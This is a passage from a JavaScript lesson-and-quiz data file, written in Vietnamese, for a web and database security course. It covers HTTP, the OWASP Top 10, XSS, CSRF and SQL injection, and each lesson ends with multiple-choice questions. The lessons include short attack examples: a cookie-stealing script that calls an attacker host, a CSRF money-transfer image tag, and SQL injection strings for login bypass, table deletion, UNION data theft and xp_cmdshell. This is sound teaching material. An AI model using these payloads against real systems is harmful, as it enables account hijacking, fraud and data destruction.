/* MÔN AN TOÀN ỨNG DỤNG WEB VÀ CSDL - CHƯƠNG 1, 2 */
window.LESSONS = window.LESSONS || [];

LESSONS.push({
  id: 'web1', subject: 'web', chapter: 'w1',
  title: 'Giao thức HTTP và các thành phần của ứng dụng web',
  summary: 'HTTP/HTTPS, mô hình request-response, trình duyệt, máy chủ web, mã trạng thái, URL/URI, session và cookie, script engine, máy chủ CSDL.',
  source: 'Slide WebDBSecurity Chương 1, mục 1.1',
  html: `
<h2>1. Giao thức HTTP</h2>
<ul>
<li>Ứng dụng web hoạt động dựa trên <b>HTTP (Hyper-Text Transfer Protocol)</b>, giao thức <b>tầng ứng dụng</b> của bộ TCP/IP, chuyên truyền siêu văn bản. Cổng chuẩn <b>80</b>.</li>
<li><b>HTTPS</b> (Secure HTTP) dùng cho ứng dụng cần an toàn thông tin, cổng chuẩn <b>443</b>.</li>
<li>HTTP hoạt động theo kiểu <b>yêu cầu – đáp ứng (request – response)</b> trong mô hình <b>khách – chủ</b>.</li>
<li>HTTP là giao thức <b>phi trạng thái (stateless)</b>: mỗi yêu cầu độc lập, nên cần session/cookie để duy trì trạng thái.</li>
<li>Các phương thức của HTTP/1.1: <b>GET</b> (lấy tài nguyên, chỉ nên truy vấn dữ liệu), <b>POST</b> (gửi dữ liệu lên), <b>HEAD</b> (như GET nhưng chỉ lấy header), <b>PUT</b> (tải tài nguyên lên), <b>DELETE</b> (xóa), <b>TRACE</b> (phản hồi lại yêu cầu để chẩn đoán), <b>OPTIONS</b> (hỏi phương thức được hỗ trợ), <b>CONNECT</b> (tạo đường hầm qua proxy).</li>
</ul>

<h2>2. Các thành phần của ứng dụng web</h2>
<ol>
<li>Máy khách web / trình duyệt (web client / browser)</li>
<li>Máy chủ web (web server)</li>
<li>URL/URI</li>
<li>Web session và cookies</li>
<li>Bộ diễn dịch và thực hiện server scripts (script engine)</li>
<li>Các server scripts (CGI – Common Gateway Interface)</li>
<li>Máy chủ CSDL</li>
<li>Hạ tầng mạng TCP/IP (switch, router, firewall, cáp…)</li>
</ol>

<h3>Trình duyệt web</h3>
<ul>
<li>Tạo yêu cầu, gửi yêu cầu và hiển thị kết quả. Các phương thức yêu cầu: <b>GET, HEAD, POST</b>.</li>
<li>Hiển thị văn bản, ảnh, âm thanh, video; hỗ trợ ngôn ngữ script (JavaScript), HTML, CSS…</li>
<li>Ví dụ: IE, Chrome, Firefox, Opera, Safari.</li>
</ul>

<h3>Máy chủ web</h3>
<ul>
<li>Tiếp nhận yêu cầu, xử lý và trả đáp ứng. File tĩnh: đọc từ hệ thống file cục bộ và gửi về. File script: chuyển cho bộ xử lý script, kết quả gửi cho trình duyệt.</li>
<li>Ví dụ: Apache, Microsoft IIS, nginx, IBM Websphere, Oracle web services…</li>
</ul>
<table>
<tr><th>Mã trạng thái</th><th>Ý nghĩa</th></tr>
<tr><td><b>200</b></td><td>Thành công</td></tr>
<tr><td><b>403</b></td><td>Cấm truy nhập</td></tr>
<tr><td><b>404</b></td><td>Không tìm thấy file/dữ liệu</td></tr>
<tr><td><b>500</b></td><td>Lỗi xử lý scripts trên máy chủ</td></tr>
</table>

<h3>URL và URI</h3>
<p><b>URL (Uniform Resource Locator)</b> – địa chỉ web: <code>scheme://domain:port/path?query_string#fragment_id</code></p>
<ul>
<li><b>scheme</b>: giao thức (http, https, ftp…); <b>port</b>: cổng chuẩn (80/443) thì không cần ghi.</li>
<li><b>?query_string</b>: các cặp <i>tên=giá trị</i>, ngăn cách bằng <b>&amp;</b>.</li>
<li><b>#fragment_id</b>: liên kết định vị đoạn trong trang.</li>
</ul>
<p><b>URI (Uniform Resource Identifier)</b>: chuỗi nhận dạng một địa chỉ web hoặc một tên. URI có thể là <b>URL</b> (tìm vị trí tài nguyên) hoặc <b>URN</b> (nhận dạng tên tài nguyên, ví dụ <code>urn:isbn:...</code>). Mọi URL đều là URI, nhưng không phải URI nào cũng là URL.</p>

<h3>Web session và cookie</h3>
<table>
<tr><th>Tiêu chí</th><th>Session</th><th>Cookie</th></tr>
<tr><td>Nơi lưu</td><td><b>Máy chủ</b> (tạo và lưu ID cho mỗi phiên)</td><td><b>Trình duyệt</b> của người dùng</td></tr>
<tr><td>Thời gian</td><td>Hết khi kết thúc phiên/đóng trình duyệt, tùy cấu hình máy chủ</td><td>Tồn tại đến khi hết hạn đặt sẵn</td></tr>
<tr><td>Vai trò</td><td>Tạo ứng dụng web <b>có trạng thái</b> (HTTP vốn phi trạng thái)</td><td>Thường lưu thông tin phiên (session ID) và duy trì trạng thái</td></tr>
</table>

<h3>Script engine, server scripts, máy chủ CSDL</h3>
<ul>
<li>Script engine nạp, dịch và thực hiện server scripts; làm việc kiểu <b>thông dịch</b> nên thường chậm hơn mã biên dịch. Ví dụ: ASP/ASP.NET, PHP, Perl, Python, JVM/JSP.</li>
<li>Server scripts nhúng vào trang HTML, được web server chuyển cho script engine thực hiện; kết quả trả cho trình duyệt.</li>
<li>Máy chủ CSDL chứa dữ liệu tạo trang web động; web server chạy script để truy vấn CSDL.</li>
</ul>
`,
  quiz: [
    {q:'HTTP thuộc tầng nào của bộ giao thức TCP/IP?', o:['Tầng ứng dụng','Tầng giao vận','Tầng Internet','Tầng truy nhập mạng'], a:0},
    {q:'Cổng dịch vụ chuẩn của HTTP và HTTPS lần lượt là:', o:['80 và 443','8080 và 443','80 và 8443','443 và 80'], a:0},
    {q:'HTTP hoạt động theo kiểu nào?', o:['Yêu cầu – đáp ứng trong mô hình khách – chủ','Ngang hàng (P2P)','Quảng bá (broadcast)','Hướng phiên có trạng thái'], a:0},
    {q:'Các phương thức yêu cầu được nêu cho trình duyệt web trong bài giảng là:', o:['GET, HEAD, POST','PUT, DELETE, MOVE','GET, PUT, COPY','CONNECT, TRACE, OPTIONS'], a:0},
    {q:'Mã trạng thái 403 có nghĩa là:', o:['Lỗi cấm truy nhập','Không tìm thấy file','Lỗi xử lý script trên máy chủ','Thành công'], a:0},
    {q:'Mã trạng thái 500 có nghĩa là:', o:['Lỗi xử lý scripts trên máy chủ','Cấm truy nhập','Không tìm thấy file','Yêu cầu chưa xác thực'], a:0},
    {q:'Trong URL, thành phần nằm sau dấu "?" là:', o:['Chuỗi truy vấn gồm các cặp tên=giá trị','Định danh đoạn trong trang','Số hiệu cổng','Đường dẫn file'], a:0},
    {q:'Ký tự nào ngăn cách các cặp tên=giá trị trong query string?', o:['&','#',';','/'], a:0},
    {q:'Phát biểu nào đúng về URI?', o:['URI có thể là URL hoặc URN','URI chỉ là URL','URN dùng để tìm vị trí tài nguyên','URL dùng để nhận dạng tên tài nguyên'], a:0},
    {q:'Session khác cookie ở điểm chính nào?', o:['Session lưu trên máy chủ, cookie lưu trên trình duyệt','Session lưu trên trình duyệt, cookie lưu trên máy chủ','Cả hai đều lưu trên máy chủ','Cookie chỉ tồn tại trong một phiên'], a:0},
    {q:'Web session được dùng để làm gì?', o:['Tạo ứng dụng web có trạng thái','Mã hóa đường truyền','Nén dữ liệu trang web','Cân bằng tải máy chủ'], a:0},
    {q:'Vì sao script engine thường chạy chậm hơn chương trình biên dịch?', o:['Vì làm việc theo chế độ thông dịch','Vì phải mã hóa dữ liệu','Vì chạy trên trình duyệt','Vì luôn truy vấn CSDL'], a:0},
    {q:'Phương thức HTTP chỉ lấy phần header của tài nguyên là:', o:['HEAD','GET','OPTIONS','TRACE'], a:0},
    {q:'HTTP là giao thức phi trạng thái, nghĩa là:', o:['Mỗi yêu cầu độc lập, máy chủ không tự nhớ yêu cầu trước','Không thể truyền dữ liệu','Luôn được mã hóa','Chỉ dùng một kết nối duy nhất'], a:0},
    {q:'Thành phần nào KHÔNG thuộc danh sách thành phần của ứng dụng web trong bài giảng?', o:['Hệ thống IDS ở máy người dùng','Máy chủ CSDL','URL/URI','Hạ tầng mạng TCP/IP'], a:0}
  ]
});

LESSONS.push({
  id: 'web2', subject: 'web', chapter: 'w1',
  title: 'Nguyên tắc bảo mật, Top 10 OWASP và hướng tiếp cận',
  summary: 'Phòng vệ nhiều lớp (mạng, máy chủ, ứng dụng), yêu cầu ở lớp ứng dụng, OWASP Top 10 2013/2017, ba hướng tiếp cận bảo mật ứng dụng web.',
  source: 'Slide WebDBSecurity Chương 1, mục 1.2 – 1.4',
  html: `
<h2>1. Nguyên tắc phòng vệ nhiều lớp, có chiều sâu (Defence in depth)</h2>
<table>
<tr><th>Lớp</th><th>Nội dung</th></tr>
<tr><td><b>Mạng (Network)</b></td><td>Hạ tầng mạng an toàn; cấu hình chuẩn các thiết bị: switch, router, firewall, <b>IPS/IDS</b></td></tr>
<tr><td><b>Máy chủ (Host)</b></td><td>Bảo mật hệ điều hành, bảo mật CSDL, bảo mật phần mềm/dịch vụ hệ thống</td></tr>
<tr><td><b>Ứng dụng (Application)</b></td><td>Xác thực/trao quyền, cấu hình, kiểm tra dữ liệu đầu vào, quản lý phiên, mã hóa dữ liệu, quản lý ngoại lệ, ghi logs</td></tr>
</table>

<h2>2. Top 10 OWASP</h2>
<table>
<tr><th>#</th><th>OWASP 2013</th><th>OWASP 2017 (chính thức)</th></tr>
<tr><td>A1</td><td>Injection</td><td><b>Injection (chèn mã)</b></td></tr>
<tr><td>A2</td><td>Xác thực yếu và quản lý phiên</td><td>Xác thực và quản lý phiên yếu</td></tr>
<tr><td>A3</td><td>XSS</td><td>Rò rỉ dữ liệu nhạy cảm</td></tr>
<tr><td>A4</td><td>Tham chiếu đối tượng trực tiếp không an toàn</td><td>Lỗi xử lý thành phần XML bên ngoài (<b>XXE</b>)</td></tr>
<tr><td>A5</td><td>Lỗi cấu hình an ninh</td><td>Kiểm soát truy cập yếu</td></tr>
<tr><td>A6</td><td>Rò rỉ dữ liệu nhạy cảm</td><td>Lỗi cấu hình an ninh</td></tr>
<tr><td>A7</td><td>Thiếu kiểm soát truy nhập mức chức năng</td><td>XSS</td></tr>
<tr><td>A8</td><td><b>CSRF</b></td><td>Giải tuần tự hóa không an toàn</td></tr>
<tr><td>A9</td><td>Dùng thành phần có lỗ hổng đã biết</td><td>Dùng thành phần có lỗ hổng đã biết</td></tr>
<tr><td>A10</td><td>Chuyển hướng không được kiểm tra</td><td>Thiếu giám sát và ghi log</td></tr>
</table>

<h3>Giải thích một số mục (2017)</h3>
<ul>
<li><b>Injection</b>: buffer overflow, SQL injection, XPath/XQuery injection, LDAP injection, shell command injection.</li>
<li><b>Xác thực và quản lý phiên yếu</b>: ví dụ đưa session ID lên URL không mã hóa: <code>test.aspx?session_id=12345</code>.</li>
<li><b>Rò rỉ dữ liệu nhạy cảm</b>: mật khẩu cần lưu dạng mã hóa, nên dùng <b>hàm băm 1 chiều (SHA)</b>; hạn chế truy nhập file nhạy cảm.</li>
<li><b>XXE</b>: bộ xử lý XML cũ/cấu hình kém xử lý tham chiếu thực thể bên ngoài trong tài liệu XML.</li>
<li><b>Lỗi cấu hình an ninh</b>: cấu hình ngầm định không an toàn, lưu trữ đám mây mở, HTTP header sai, thông báo lỗi chứa thông tin nhạy cảm, phần mềm không được vá.</li>
<li><b>XSS</b>: tấn công <b>trình duyệt người dùng</b> bằng cách chèn script (thường JavaScript) vào trang có lỗi.</li>
<li><b>Giải tuần tự hóa không an toàn</b>: tuần tự hóa = đối tượng → chuỗi byte; giải tuần tự hóa = chuỗi byte → đối tượng. Có thể dẫn đến <b>thực thi mã từ xa</b>, tấn công phát lại, leo thang quyền (ví dụ sửa chuỗi PHP serialize từ "user" thành "admin").</li>
<li><b>Thiếu giám sát và ghi log</b>: thời gian trung bình phát hiện vi phạm khoảng <b>200 ngày</b>.</li>
</ul>

<h3>OWASP Top 10 – 2021 (bài giảng 2021)</h3>
<ol>
<li>A01 <b>Broken Access Control</b> – Kiểm soát truy cập yếu (lên vị trí số 1)</li>
<li>A02 Cryptographic Failures – Lỗi mật mã</li>
<li>A03 Injection – Chèn mã (XSS được gộp vào đây)</li>
<li>A04 <b>Insecure Design</b> – Thiết kế không an toàn (mới)</li>
<li>A05 Security Misconfiguration – Lỗi cấu hình an ninh (XXE gộp vào)</li>
<li>A06 Vulnerable and Outdated Components – Thành phần cũ, có lỗi</li>
<li>A07 Identification and Authentication Failures – Lỗi nhận dạng và xác thực</li>
<li>A08 <b>Software and Data Integrity Failures</b> – Lỗi toàn vẹn phần mềm và dữ liệu (mới, gồm giải tuần tự hóa không an toàn)</li>
<li>A09 Security Logging and Monitoring Failures – Lỗi ghi log và giám sát</li>
<li>A10 <b>SSRF</b> – Server-Side Request Forgery, giả mạo yêu cầu phía máy chủ (mới)</li>
</ol>

<h2>3. Các phương pháp tiếp cận bảo mật ứng dụng web</h2>
<ol>
<li><b>Luôn kiểm tra dữ liệu đầu vào</b>: không bao giờ tin người dùng; kiểm tra kích thước, định dạng, nội dung; dùng bộ lọc.</li>
<li><b>Giảm thiểu các giao diện có thể bị tấn công</b>: hạn chế người dùng truy nhập trực tiếp CSDL; phân quyền "vừa đủ".</li>
<li><b>Phòng vệ có chiều sâu</b>.</li>
</ol>
`,
  quiz: [
    {q:'Nguyên tắc phòng vệ nhiều lớp cho ứng dụng web gồm các lớp nào?', o:['Mạng, máy chủ, ứng dụng','Vật lý, mạng, người dùng','Trình duyệt, máy chủ, CSDL','Phần cứng, phần mềm, dữ liệu'], a:0},
    {q:'Bảo mật hệ điều hành và CSDL thuộc lớp bảo mật nào?', o:['Lớp máy chủ (Host)','Lớp mạng','Lớp ứng dụng','Lớp người dùng'], a:0},
    {q:'Kiểm tra dữ liệu đầu vào và quản lý phiên thuộc lớp bảo mật nào?', o:['Lớp ứng dụng','Lớp mạng','Lớp máy chủ','Lớp vật lý'], a:0},
    {q:'Theo OWASP 2017, nguy cơ đứng đầu (A1) là:', o:['Injection (chèn mã)','XSS','CSRF','Lỗi cấu hình an ninh'], a:0},
    {q:'Mục nào có trong OWASP 2013 nhưng không còn trong OWASP 2017?', o:['CSRF','Injection','XSS','Dùng thành phần có lỗ hổng đã biết'], a:0},
    {q:'XXE là lỗi liên quan đến:', o:['Xử lý các thành phần XML bên ngoài','Mã hóa cookie','Giao thức DNS','Tràn số nguyên'], a:0},
    {q:'Tuần tự hóa (serialization) là quá trình:', o:['Chuyển đối tượng thành chuỗi byte','Chuyển chuỗi byte thành đối tượng','Mã hóa dữ liệu bằng khóa bí mật','Nén dữ liệu trước khi gửi'], a:0},
    {q:'Giải tuần tự hóa không an toàn có thể dẫn đến hậu quả nghiêm trọng nào?', o:['Thực hiện mã từ xa','Mất kết nối mạng vật lý','Tăng tốc độ truy vấn','Hỏng ổ cứng'], a:0},
    {q:'Theo bài giảng, mật khẩu nên được lưu như thế nào?', o:['Dùng hàm băm một chiều (như SHA)','Lưu dạng rõ trong CSDL','Mã hóa base64','Lưu trong cookie'], a:0},
    {q:'Đưa session ID lên URL không mã hóa là ví dụ của lỗi:', o:['Xác thực và quản lý phiên yếu','XXE','Giải tuần tự hóa','Thiếu ghi log'], a:0},
    {q:'Theo nghiên cứu được trích dẫn, thời gian trung bình để phát hiện vi phạm do thiếu giám sát/ghi log là khoảng:', o:['200 ngày','2 ngày','20 ngày','2 năm'], a:0},
    {q:'XSS là dạng tấn công nhắm vào:', o:['Trình duyệt người dùng','Máy chủ CSDL','Router','Hệ điều hành máy chủ'], a:0},
    {q:'Theo OWASP Top 10 – 2021, nguy cơ đứng đầu (A01) là:', o:['Broken Access Control (kiểm soát truy cập yếu)','Injection','Cryptographic Failures','SSRF'], a:0},
    {q:'SSRF trong OWASP 2021 là viết tắt của:', o:['Server-Side Request Forgery','Secure Session Replay Filter','SQL Server Remote Function','Same-Site Resource Format'], a:0},
    {q:'Hướng tiếp cận nào KHÔNG nằm trong 3 hướng tiếp cận bảo mật ứng dụng web của bài giảng?', o:['Chỉ dựa vào kiểm tra ở phía client','Luôn kiểm tra dữ liệu đầu vào','Giảm thiểu giao diện có thể bị tấn công','Phòng vệ có chiều sâu'], a:0}
  ]
});

LESSONS.push({
  id: 'web3', subject: 'web', chapter: 'w2',
  title: 'Tấn công XSS (Cross-Site Scripting)',
  summary: 'Khái niệm, vị trí chèn mã, 3 loại XSS (Stored, Reflected, DOM-based), kỹ thuật vượt bộ lọc, ví dụ Samy, các biện pháp phòng chống.',
  source: 'Slide WebDBSecurity Chương 2, mục 2.1',
  html: `
<h2>1. Khái niệm</h2>
<ul>
<li>XSS: tin tặc <b>chèn mã script</b> (thường JavaScript, có thể VBScript, ActionScript…) vào trang web có lỗ hổng. Khi người dùng mở trang, mã chạy trên <b>trình duyệt nạn nhân</b>.</li>
<li>Mục đích: <b>đánh cắp cookie/session</b>, thông tin nhạy cảm, chuyển hướng tới trang độc hại, thay đổi nội dung trang, cài mã độc…</li>
<li>Nguyên nhân: ứng dụng <b>không kiểm tra/lọc dữ liệu đầu vào và không mã hóa đầu ra</b>.</li>
<li>Vị trí chèn mã: các trường nhập liệu (form, comment, tìm kiếm), tham số URL, HTTP header…</li>
</ul>

<h2>2. Các loại XSS</h2>
<table>
<tr><th>Loại</th><th>Đặc điểm</th></tr>
<tr><td><b>Stored XSS</b> (lưu trữ)</td><td>Mã độc được <b>lưu vào CSDL</b> của trang (bình luận, diễn đàn, hồ sơ). Mọi người xem trang đều bị. <b>Nguy hiểm nhất</b>.</td></tr>
<tr><td><b>Reflected XSS</b> (phản xạ)</td><td>Mã nằm trong <b>tham số yêu cầu</b> (URL) và được máy chủ <b>phản hồi ngay</b> vào trang. Cần lừa nạn nhân bấm vào link độc.</td></tr>
<tr><td><b>DOM-based XSS</b></td><td>Lỗi nằm ở <b>mã script phía client</b> xử lý DOM (ví dụ document.location, document.write); dữ liệu có thể không đi qua máy chủ.</td></tr>
</table>

<h2>3. Ví dụ và kỹ thuật vượt bộ lọc</h2>
<ul>
<li>Ví dụ: <code>&lt;script&gt;document.location='http://attacker/steal?c='+document.cookie&lt;/script&gt;</code></li>
<li><b>Samy (MySpace, 2005)</b>: vượt bộ lọc XSS, đặt JavaScript trong trang profile (stored XSS). Ai xem profile sẽ tự thêm Samy vào danh sách bạn bè và bị chép mã sang profile của mình. Trong khoảng <b>1 giờ</b> Samy có gần <b>1 triệu</b> bạn.</li>
<li>Vượt bộ lọc: đổi hoa/thường (<code>&lt;ScRiPt&gt;</code>), dùng thuộc tính sự kiện (<code>&lt;img src=x onerror=...&gt;</code>), mã hóa ký tự (URL encoding, HTML entity), chèn ký tự đặc biệt, lồng thẻ…</li>
</ul>

<h2>4. Phòng chống</h2>
<ul>
<li><b>Lọc (filter)</b> dữ liệu đầu vào: loại bỏ thẻ/ký tự nguy hiểm, dùng <b>danh sách trắng</b> (whitelist) tốt hơn danh sách đen.</li>
<li><b>Mã hóa đầu ra (escape/encode)</b>: chuyển <code>&lt; &gt; " ' &amp;</code> thành HTML entity trước khi hiển thị. Đây là biện pháp hiệu quả hơn chỉ lọc.</li>
<li>Dùng thư viện chuẩn: <b>OWASP ESAPI</b>, <b>Microsoft AntiXSS</b>.</li>
<li>Đặt cookie <b>HttpOnly</b> để script không đọc được; dùng Content Security Policy.</li>
<li>Phía người dùng: cập nhật trình duyệt, dùng tiện ích như <b>NoScript</b>, cẩn trọng với link lạ.</li>
</ul>
`,
  quiz: [
    {q:'Trong tấn công XSS, mã độc được thực hiện ở đâu?', o:['Trên trình duyệt của người dùng nạn nhân','Trên máy chủ CSDL','Trên router','Trên máy chủ DNS'], a:0},
    {q:'Mục đích phổ biến nhất của XSS là:', o:['Đánh cắp cookie/phiên làm việc của người dùng','Xóa bảng trong CSDL','Làm ngập lụt băng thông','Bẻ khóa mật khẩu Wi-Fi'], a:0},
    {q:'Loại XSS mà mã độc được lưu trong CSDL của trang web là:', o:['Stored XSS','Reflected XSS','DOM-based XSS','Blind XSS phản xạ'], a:0},
    {q:'Loại XSS cần lừa nạn nhân bấm vào một đường link chứa mã độc trong tham số là:', o:['Reflected XSS','Stored XSS','CSRF','SQL injection'], a:0},
    {q:'DOM-based XSS có đặc điểm:', o:['Lỗi nằm ở mã script phía client xử lý DOM','Mã độc luôn được lưu vào CSDL','Chỉ khai thác máy chủ IIS','Không cần trình duyệt'], a:0},
    {q:'Loại XSS thường được đánh giá nguy hiểm nhất vì ảnh hưởng mọi người xem trang là:', o:['Stored XSS','Reflected XSS','DOM-based XSS','Self-XSS'], a:0},
    {q:'Sâu Samy năm 2005 khai thác lỗi XSS trên mạng xã hội nào?', o:['MySpace','Facebook','Twitter','Yahoo'], a:0},
    {q:'Nhờ tấn công XSS, trong khoảng 1 giờ Samy có được khoảng bao nhiêu bạn bè?', o:['Gần 1 triệu','Khoảng 1000','Khoảng 10 nghìn','Hơn 100 triệu'], a:0},
    {q:'Viết thẻ dạng <ScRiPt> để tấn công là kỹ thuật:', o:['Vượt bộ lọc XSS','Chèn mã SQL','Duyệt đường dẫn','DNS rebinding'], a:0},
    {q:'Biện pháp mã hóa đầu ra (escape) trong phòng chống XSS là:', o:['Chuyển các ký tự đặc biệt như < > thành HTML entity trước khi hiển thị','Mã hóa toàn bộ CSDL bằng AES','Dùng HTTPS cho mọi trang','Băm mật khẩu bằng SHA'], a:0},
    {q:'Thư viện nào được nêu để phòng chống XSS?', o:['OWASP ESAPI và Microsoft AntiXSS','SQLmap','Wireshark','Nmap'], a:0},
    {q:'Thuộc tính cookie giúp hạn chế script đọc cookie khi bị XSS là:', o:['HttpOnly','Expires','Path','Domain'], a:0},
    {q:'Nguyên nhân gốc rễ của lỗ hổng XSS là:', o:['Không kiểm tra đầu vào và không mã hóa đầu ra','Dùng HTTP thay vì FTP','Máy chủ thiếu RAM','Dùng mật khẩu yếu'], a:0}
  ]
});

LESSONS.push({
  id: 'web4', subject: 'web', chapter: 'w2',
  title: 'Tấn công CSRF (Cross-Site Request Forgery)',
  summary: 'Cơ chế giả mạo yêu cầu liên trang, ví dụ bank.com, khác biệt với XSS, các biện pháp phòng chống: token đồng bộ, CAPTCHA, ViewState, CSRF Guard, OTP.',
  source: 'Slide WebDBSecurity Chương 2, mục 2.2',
  html: `
<h2>1. Khái niệm</h2>
<ul>
<li>CSRF (còn gọi XSRF, "session riding"): lừa trình duyệt của người dùng <b>đã đăng nhập</b> gửi một <b>yêu cầu giả mạo</b> đến website tin cậy, thực hiện hành động ngoài ý muốn (chuyển tiền, đổi mật khẩu, đổi email…).</li>
<li>Khai thác việc trình duyệt <b>tự động gửi kèm cookie/phiên</b> với mọi yêu cầu đến site đó. Máy chủ tưởng yêu cầu là hợp lệ.</li>
<li>Khác XSS: XSS khai thác lòng tin của người dùng vào website; <b>CSRF khai thác lòng tin của website vào trình duyệt người dùng</b>.</li>
</ul>

<h2>2. Ví dụ bank.com</h2>
<ol>
<li>Người dùng đăng nhập <code>bank.com</code>, phiên còn hiệu lực.</li>
<li>Tin tặc gửi email/trang chứa: <code>&lt;img src="http://bank.com/transfer?to=attacker&amp;amount=1000"&gt;</code></li>
<li>Khi nạn nhân mở trang, trình duyệt tự gửi yêu cầu kèm cookie phiên → ngân hàng thực hiện chuyển tiền.</li>
</ol>
<p>Dùng POST thay GET không đủ chống CSRF vì tin tặc vẫn có thể tạo form tự gửi bằng JavaScript.</p>

<h2>3. Phòng chống</h2>
<ul>
<li><b>Synchronizer token (token đồng bộ)</b>: chèn token ngẫu nhiên, bí mật, gắn với phiên vào mỗi form; máy chủ kiểm tra token trước khi xử lý.</li>
<li><b>CAPTCHA</b> hoặc yêu cầu nhập lại mật khẩu cho thao tác quan trọng.</li>
<li><b>ViewState</b> (ASP.NET) kết hợp ViewStateUserKey.</li>
<li>Thư viện <b>OWASP CSRF Guard</b>.</li>
<li><b>OTP</b> (mật khẩu một lần) để xác nhận giao dịch.</li>
<li>Kiểm tra Referer/Origin; cookie SameSite; đăng xuất sau khi dùng; không vừa đăng nhập site quan trọng vừa duyệt site lạ.</li>
</ul>
`,
  quiz: [
    {q:'CSRF là viết tắt của:', o:['Cross-Site Request Forgery','Cross-Site Resource Filter','Client-Side Request Function','Cross-Server Remote File'], a:0},
    {q:'Điều kiện để tấn công CSRF thành công là:', o:['Nạn nhân đang có phiên đăng nhập hợp lệ trên website mục tiêu','Website không dùng CSDL','Nạn nhân tắt JavaScript','Máy chủ dùng IIS'], a:0},
    {q:'CSRF khai thác điều gì?', o:['Website tin tưởng yêu cầu đến từ trình duyệt đã xác thực','Người dùng tin tưởng nội dung website','Lỗi tràn bộ đệm trên máy chủ','Lỗi cấu hình DNS'], a:0},
    {q:'Trong ví dụ bank.com, tin tặc có thể nhúng yêu cầu chuyển tiền vào thẻ HTML nào để trình duyệt tự gửi?', o:['<img src="...">','<title>','<meta charset>','<br>'], a:0},
    {q:'Biện pháp chống CSRF hiệu quả và phổ biến nhất là:', o:['Dùng token ngẫu nhiên đồng bộ (synchronizer token) trong mỗi form','Chỉ dùng phương thức POST','Mã hóa CSDL','Dùng tường lửa mạng'], a:0},
    {q:'Vì sao chỉ đổi GET sang POST không đủ chống CSRF?', o:['Tin tặc vẫn tạo được form tự động gửi POST bằng JavaScript','POST không gửi kèm cookie','POST bị trình duyệt chặn','POST luôn được mã hóa'], a:0},
    {q:'Thư viện của OWASP dùng để chống CSRF là:', o:['CSRF Guard','ESAPI AntiSQL','ModSecurity CRS','Dependency-Check'], a:0},
    {q:'Biện pháp nào KHÔNG giúp chống CSRF?', o:['Lưu mật khẩu dạng băm trong CSDL','CAPTCHA cho thao tác quan trọng','OTP xác nhận giao dịch','ViewState kèm khóa người dùng'], a:0},
    {q:'Điểm khác cơ bản giữa CSRF và XSS là:', o:['CSRF không cần chèn script vào trang mục tiêu, mà giả mạo yêu cầu từ trình duyệt nạn nhân','CSRF chỉ tấn công CSDL','XSS không chạy trên trình duyệt','CSRF luôn cần mật khẩu của nạn nhân'], a:0},
    {q:'Hậu quả điển hình của CSRF là:', o:['Thực hiện hành động trái phép dưới danh nghĩa nạn nhân như chuyển tiền, đổi mật khẩu','Lộ mã nguồn máy chủ','Làm sập router','Mã hóa ổ cứng nạn nhân'], a:0}
  ]
});

LESSONS.push({
  id: 'web5', subject: 'web', chapter: 'w2',
  title: 'Tấn công chèn mã SQL (SQL Injection)',
  summary: 'Nguyên nhân, vượt xác thực bằng OR 1=1, chèn lệnh DELETE/UPDATE/DROP, UNION SELECT, dò cấu trúc CSDL, chạy lệnh hệ điều hành, phòng chống.',
  source: 'Slide WebDBSecurity Chương 2, mục 2.3; Chương 3, mục 3.4.1',
  html: `
<h2>1. Nguyên nhân</h2>
<ul>
<li>Dùng <b>câu lệnh SQL động</b> ghép trực tiếp dữ liệu người dùng.</li>
<li><b>Thiếu kiểm tra và lọc</b> dữ liệu đầu vào.</li>
</ul>
<p>Hậu quả: vượt qua xác thực; thêm/sửa/xóa dữ liệu; xóa bảng, xóa cả CSDL; đánh cắp dữ liệu; chiếm quyền điều khiển hệ thống.</p>

<h2>2. Các dạng tấn công</h2>
<h3>Vượt qua xác thực</h3>
<pre>SELECT * FROM users WHERE username='$u' AND password='$p'
Nhập username: ' OR 1=1--   → điều kiện luôn đúng, phần còn lại bị chú thích</pre>
<h3>Chèn thêm lệnh (piggy-back)</h3>
<p>Dùng dấu <code>;</code> để nối lệnh: <code>'; DELETE FROM users--</code>, <code>'; UPDATE ...</code>, <code>'; DROP TABLE ...--</code>, <code>'; INSERT ...</code></p>
<h3>Đánh cắp dữ liệu bằng UNION SELECT</h3>
<ul>
<li>Dùng <code>ORDER BY n</code> để dò số cột của câu truy vấn gốc.</li>
<li>Dùng <code>UNION SELECT</code> để nối kết quả từ bảng khác (số cột và kiểu phải tương thích).</li>
<li>Lấy thông tin hệ thống: <code>@@version</code>.</li>
</ul>
<h3>Dò cấu trúc CSDL (MS SQL) – chèn mã SQL "mù"</h3>
<pre>SELECT name FROM sys.objects WHERE type='U'      -- liệt kê bảng
SELECT a.name FROM sys.columns a JOIN sys.objects b ON a.object_id=b.object_id WHERE b.name='users'</pre>
<p>Thông tin có thể lấy từ <b>log lỗi chi tiết</b> hoặc từ các lệnh truy vấn thông tin CSDL.</p>
<h3>Thực hiện lệnh hệ điều hành, gửi mail</h3>
<ul>
<li><code>xp_cmdshell</code>: thủ tục mở rộng của MS SQL cho phép chạy lệnh HĐH.</li>
<li><code>sp_send_dbmail</code>: gửi dữ liệu đánh cắp qua email.</li>
<li>Kết hợp với XSS: chèn script vào dữ liệu qua SQL injection.</li>
</ul>

<h2>3. Phòng chống</h2>
<ul>
<li><b>Kiểm tra, lọc kỹ dữ liệu đầu vào</b>; dùng bộ lọc, <b>biểu thức chính quy</b>.</li>
<li>Dùng <b>thủ tục (stored procedures)</b>, câu truy vấn <b>tham số hóa</b>; hạn chế tối đa SQL động.</li>
<li>Cấp <b>quyền tối thiểu</b> cho tài khoản kết nối CSDL; <b>không dùng sa/root</b> cho ứng dụng.</li>
<li>Tắt thông báo lỗi chi tiết; vô hiệu hóa xp_cmdshell.</li>
<li>Dùng công cụ rà quét lỗ hổng: <b>SQLmap</b>, Acunetix…</li>
</ul>
`,
  quiz: [
    {q:'Nguyên nhân chính của lỗ hổng SQL injection là:', o:['Dùng SQL động ghép dữ liệu người dùng và thiếu kiểm tra đầu vào','Dùng HTTPS','Dùng thủ tục lưu sẵn','Dùng tường lửa'], a:0},
    {q:"Chuỗi ' OR 1=1-- thường được dùng để:", o:['Vượt qua khâu xác thực đăng nhập','Liệt kê tên bảng','Gửi email','Dò số cột'], a:0},
    {q:'Trong chuỗi tấn công, ký hiệu -- (trong MS SQL) có tác dụng:', o:['Chú thích (bỏ qua) phần còn lại của câu lệnh','Nối hai câu lệnh','Kết thúc chuỗi ký tự','So sánh bằng'], a:0},
    {q:'Mệnh đề dùng để dò số cột của câu truy vấn gốc là:', o:['ORDER BY','GROUP BY','HAVING','WHERE'], a:0},
